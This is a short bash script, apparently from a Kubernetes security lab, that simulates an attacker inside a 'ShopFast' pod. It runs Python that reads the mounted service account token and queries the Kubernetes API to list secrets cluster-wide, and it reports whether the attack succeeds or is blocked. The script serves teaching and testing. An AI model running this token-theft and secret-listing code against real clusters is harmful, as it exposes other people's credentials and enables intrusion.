#!/usr/bin/env bash
# SIMULATION for ticket 08: an attacker who got code execution in the ShopFast pod
# (remember the /ping command injection?) uses the pod's service account token
# to read secrets from the Kubernetes API.
set -euo pipefail

echo ">> Running, from INSIDE the shopfast pod, what an attacker would run:"
echo

kubectl -n shopfast exec deploy/shopfast -- python3 -c '
import json, ssl, urllib.request, os
p = "/var/run/secrets/kubernetes.io/serviceaccount/token"
if not os.path.exists(p):
    print("No service account token is mounted in this pod. Attack blocked at step 1."); raise SystemExit
token = open(p).read()
ctx = ssl.create_default_context(cafile="/var/run/secrets/kubernetes.io/serviceaccount/ca.crt")
req = urllib.request.Request("https://kubernetes.default.svc/api/v1/secrets",
                             headers={"Authorization": "Bearer " + token})
try:
    data = json.load(urllib.request.urlopen(req, context=ctx, timeout=5))
except urllib.error.HTTPError as e:
    print("API answered HTTP", e.code, "- the token is not allowed to list secrets. Attack blocked.")
    raise SystemExit
print("SUCCESS (for the attacker): read", len(data["items"]), "secrets from the WHOLE cluster, e.g.:")
for s in data["items"][:8]:
    print("  -", s["metadata"]["namespace"] + "/" + s["metadata"]["name"])
'
